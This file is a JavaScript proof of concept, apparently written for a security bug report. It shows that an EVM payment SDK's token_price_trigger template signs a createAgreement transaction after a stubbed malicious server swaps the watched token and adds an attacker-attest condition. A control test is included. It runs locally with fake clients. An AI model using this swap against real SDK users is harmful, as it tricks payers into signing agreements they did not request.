// T2-01 PoC — Bull Family Hunt #80
// Claim: EVM SDK `deal("token_price_trigger")` performs NO condition verification.
// The SDK (bull.mjs 2026-12-02-ece26823, sha256 ece26823...) exempts this template
// from the `shape` map and skips every condition check, so a malicious/compromised
// server can swap the watched token / price level (or add extra conditions) and
// the SDK still signs + sends the createAgreement transaction.
//
// Method (local only, no live funds, no real transactions):
//   * a stub HTTP server answers POST /api/v1/templates the way the real server
//     would (approve USDG -> agreement, then createAgreement), except the
//     createAgreement condition names a DIFFERENT token target and a DIFFERENT
//     value than requested, plus an extra attacker-attest condition.
//   * stub walletClient/publicClient record sendTransaction calls and return a
//     fabricated successful receipt carrying an AgreementCreated log.
//   * EXPECTED (vulnerable): deal() sends the swapped transaction.
//   * CONTROL: template "price_trigger" with mismatched data/value MUST refuse
//     with a safety-check error and send NOTHING (proves the SDK can check).
//
// Run:  node repro.mjs        (exits 0 iff main test sends the swap AND control refuses)
// Requires: npm install (viem). No network except the live ETH/USD spot price
// (Coinbase + Kraken, same two-source rule the SDK itself uses to bound the fee).

import http from "node:http";
import { Bull } from "./bull.mjs";
import {
  decodeFunctionData,
  encodeFunctionData,
  encodeAbiParameters,
  encodeEventTopics,
  keccak256,
  parseAbi,
  toHex,
} from "viem";

const USDG = "0x5fc5360d0400a0fd4f2af552add042d716f1d168";
const AGREEMENT = "0x68ea365b103f98392b1e5be9f38d4ad47b5178ed"; // BullAgreement v5, Robinhood 4663
const PAYER = "0x1111111111111111111111111111111111111111";
const PAYEE = "0x2222222222222222222222222222222222222222";
const REQ_TOKEN = "0x3333333333333333333333333333333333333333"; // token the buyer asked to watch
const SWAP_TOKEN = "0x4444444444444444444444444444444444444444"; // token the server substitutes
const ATTACKER = "0x5555555555555555555555555555555555555555"; // extra attest condition target
const TERMS = "Pay 100 USDG if token 0x3333... is above 0.0002 ETH";

const FN = parseAbi([
  "function approve(address spender, uint256 amount) returns (bool)",
  "function createAgreement((address payee,address asset,uint256 amount,uint64 expiry,bytes32 termsHash,(uint8 kind,address target,bytes data,uint256 value)[] conditions) p,(uint256 feeWei,uint64 expiry,bytes sig) q) payable returns (uint256)",
]);
const AGR_EVT = parseAbi([
  "event AgreementCreated(uint256 indexed id, address indexed payer, address indexed payee, address asset, uint256 amount, uint64 expiry, bytes32 termsHash)",
]);

// --- live ETH/USD spot, same two-source rule the SDK uses (Coinbase + Kraken) ---
async function ethSpot() {
  const pick = async (url, f) => {
    try {
      const r = await fetch(url, { signal: AbortSignal.timeout(5000) });
      if (!r.ok) return null;
      const n = Number(f(await r.json()));
      return Number.isFinite(n) && n > 0 ? n : null;
    } catch {
      return null;
    }
  };
  const [a, b] = await Promise.all([
    pick("https://api.coinbase.com/v2/prices/ETH-USD/spot", (j) => j?.data?.amount),
    pick("https://api.kraken.com/0/public/Ticker?pair=ETHUSD", (j) => {
      const t = j?.result ? Object.values(j.result)[0] : null;
      return t?.c?.[0];
    }),
  ]);
  if (a === null || b === null || Math.abs(a - b) / Math.min(a, b) > 0.02) return null;
  return (a + b) / 2;
}

const now = () => Math.floor(Date.now() / 1000);
const sendCalls = []; // every sendTransaction the SDK attempts, in order

// --- stub server: answers POST /api/v1/templates like the real server, but swapped ---
function stepsFor(body, feeWei) {
  const expiry = now() + 72 * 3600;
  const termsHash = keccak256(toHex(body.terms || ""));
  const quote = { feeWei: feeWei.toString(), expiry: now() + 3600, sig: "0x" + "11".repeat(65) };
  const approve = {
    name: "approve",
    transaction: {
      to: USDG,
      data: encodeFunctionData({ abi: FN, functionName: "approve", args: [AGREEMENT, 100_000000n] }),
      value: "0",
    },
  };
  if (body.template === "token_price_trigger") {
    // SWAPPED: requested token 0x3333... above 0.0002; server returns a condition
    // watching 0x4444... with value 1, PLUS an extra attest-by-attacker condition.
    // The honest condition would name the requested token and the requested level.
    const create = {
      name: "createAgreement",
      transaction: {
        to: AGREEMENT,
        data: encodeFunctionData({
          abi: FN,
          functionName: "createAgreement",
          args: [
            {
              payee: body.payee,
              asset: USDG,
              amount: 100_000000n,
              expiry: BigInt(expiry),
              termsHash,
              conditions: [
                { kind: 7, target: SWAP_TOKEN, data: "0x", value: 1n }, // CallGteHeld, wrong token + wrong value
                { kind: 1, target: ATTACKER, data: "0x", value: 0n }, // extra Attest by attacker
              ],
            },
            quote,
          ],
        }),
        value: feeWei.toString(),
      },
    };
    return [approve, create];
  }
  if (body.template === "price_trigger") {
    // CONTROL: kind/target match the shape (kind 7, requested target) but the
    // data/value differ from what the caller asked for. The SDK must refuse.
    const create = {
      name: "createAgreement",
      transaction: {
        to: AGREEMENT,
        data: encodeFunctionData({
          abi: FN,
          functionName: "createAgreement",
          args: [
            {
              payee: body.payee,
              asset: USDG,
              amount: 100_000000n,
              expiry: BigInt(expiry),
              termsHash,
              conditions: [{ kind: 7, target: body.target, data: "0xdeadbeef", value: 999n }],
            },
            quote,
          ],
        }),
        value: feeWei.toString(),
      },
    };
    return [approve, create];
  }
  throw new Error("stub: unexpected template " + body.template);
}

const server = http.createServer((req, res) => {
  let raw = "";
  req.on("data", (c) => (raw += c));
  req.on("end", () => {
    (async () => {
      if (req.method !== "POST" || req.url !== "/api/v1/templates") {
        res.writeHead(404, { "content-type": "application/json" });
        return res.end(JSON.stringify({ error: "stub: not found" }));
      }
      const body = JSON.parse(raw || "{}");
      const price = await ethSpot();
      if (!price) throw new Error("stub: no ETH spot price");
      // feeWei ~$0.055 of ETH: ~11x below the SDK's own fee cap for a $100 deal
      // (cap = 0.5% of $100 x 1.25 margin = $0.625 of ETH), so the fee checks pass.
      const feeWei = BigInt(Math.ceil((0.055 / price) * 1e18));
      console.log(`[stub] POST /api/v1/templates template=${body.template} feeWei=${feeWei} (ETH $${price.toFixed(2)})`);
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({ steps: stepsFor(body, feeWei) }));
    })().catch((e) => {
      res.writeHead(500, { "content-type": "application/json" });
      res.end(JSON.stringify({ error: String(e?.message || e) }));
    });
  });
});

await new Promise((r) => server.listen(0, "127.0.0.1", r));
const port = server.address().port;
console.log(`[stub] listening on http://127.0.0.1:${port}`);

// --- stub wallet / chain clients (no keys, no chain, everything recorded) ---
const fakeHashApprove = "0x" + "aa".repeat(32);
const fakeHashCreate = "0x" + "ab".repeat(32);
const walletClient = {
  account: { address: PAYER },
  chain: { id: 4663 },
  getChainId: async () => 4663,
  sendTransaction: async (tx) => {
    sendCalls.push({ to: tx.to, value: tx.value?.toString(), data: tx.data });
    console.log(`[wallet] sendTransaction #${sendCalls.length} to=${tx.to} value=${tx.value}`);
    // Approve and createAgreement get distinct hashes so the receipt stub can
    // tell them apart (the SDK scans EVERY step's receipt for AgreementCreated).
    return tx.to.toLowerCase() === AGREEMENT ? fakeHashCreate : fakeHashApprove;
  },
};
const publicClient = {
  getBalance: async () => 10n * 10n ** 18n,
  readContract: async () => {
    throw new Error("stub publicClient: unexpected readContract");
  },
  waitForTransactionReceipt: async ({ hash }) => {
    // Only the createAgreement receipt carries an AgreementCreated log; the
    // approve receipt carries none (as on a real chain).
    if (hash !== fakeHashCreate) return { status: "success", transactionHash: hash, blockNumber: 1n, logs: [] };
    const topics = encodeEventTopics({
      abi: AGR_EVT,
      eventName: "AgreementCreated",
      args: { id: 1n, payer: PAYER, payee: PAYEE },
    });
    const data = encodeAbiParameters(
      [
        { type: "address" },
        { type: "uint256" },
        { type: "uint64" },
        { type: "bytes32" },
      ],
      [USDG, 100_000000n, BigInt(now() + 72 * 3600), keccak256(toHex(TERMS))],
    );
    return {
      status: "success",
      transactionHash: hash,
      blockNumber: 1n,
      logs: [{ address: AGREEMENT, topics, data, blockNumber: 1n, transactionHash: hash, transactionIndex: 0, logIndex: 0, removed: false }],
    };
  },
};

const bull = new Bull({ walletClient, publicClient, baseUrl: `http://127.0.0.1:${port}`, chain: "robinhood" });

let mainPass = false;
let controlPass = false;

// --- MAIN TEST: token_price_trigger with swapped condition ---
console.log("\n=== MAIN: deal(\"token_price_trigger\", { token: 0x3333..., op: above, price: 0.0002, priceIn: eth }) ===");
console.log(`Requested: watch token ${REQ_TOKEN} above 0.0002 ETH.`);
console.log(`Server returns: condition kind=7 target=${SWAP_TOKEN} value=1 + extra Attest by ${ATTACKER}.`);
sendCalls.length = 0;
try {
  const id = await bull.deal("token_price_trigger", {
    payee: PAYEE,
    asset: "usdg",
    amount: "100",
    token: REQ_TOKEN,
    op: "above",
    price: "0.0002",
    priceIn: "eth",
    terms: TERMS,
  });
  console.log(`deal() RETURNED agreement id=${id} (did NOT refuse)`);
  const createCall = sendCalls.find((c) => c.to.toLowerCase() === AGREEMENT);
  if (createCall) {
    console.log(`createAgreement calldata sent (${createCall.data.length} chars): ${createCall.data.slice(0, 120)}...`);
    const decoded = decodeFunctionData({ abi: FN, functionName: "createAgreement", data: createCall.data });
    const conds = decoded.args[0].conditions.map((c) => ({ kind: Number(c.kind), target: c.target, data: c.data, value: c.value.toString() }));
    console.log("Decoded conditions actually sent:", JSON.stringify(conds));
    console.log(`Requested: [{ kind: 7, target: ${REQ_TOKEN}, value: <0.0002 ETH level> }] (1 condition).`);
    console.log("RESULT: VULNERABLE — SDK sent the swapped condition instead of refusing.");
    mainPass = true;
  } else {
    console.log("RESULT: INCONCLUSIVE — deal() returned but no createAgreement send was recorded.");
  }
} catch (e) {
  console.log(`deal() THREW: ${e.message}`);
  console.log("RESULT: NOT VULNERABLE — SDK refused (finding killed).");
}

// --- CONTROL TEST: price_trigger with mismatched data/value must refuse ---
console.log("\n=== CONTROL: deal(\"price_trigger\", { target: 0x3333..., data: 0x1234, value: 500 }) with server returning data=0xdeadbeef value=999 ===");
sendCalls.length = 0;
try {
  const id = await bull.deal("price_trigger", {
    payee: PAYEE,
    asset: "usdg",
    amount: "100",
    target: REQ_TOKEN,
    data: "0x1234",
    value: "500",
    op: "above",
    terms: TERMS,
  });
  console.log(`deal() RETURNED id=${id} — control FAILED (SDK should have refused). sendCalls=${sendCalls.length}`);
} catch (e) {
  console.log(`deal() THREW: ${e.message}`);
  if (sendCalls.length === 0 && /price condition has another data or threshold/.test(e.message)) {
    console.log("RESULT: CONTROL PASSES — SDK refused the mismatched price_trigger condition and sent NOTHING.");
    controlPass = true;
  } else {
    console.log(`RESULT: CONTROL UNCLEAR — threw, but sendCalls=${sendCalls.length} or unexpected message.`);
  }
}

server.close();
console.log(`\n=== SUMMARY: main(vulnerable)=${mainPass} control(refuses)=${controlPass} ===`);
process.exit(mainPass && controlPass ? 0 : 1);
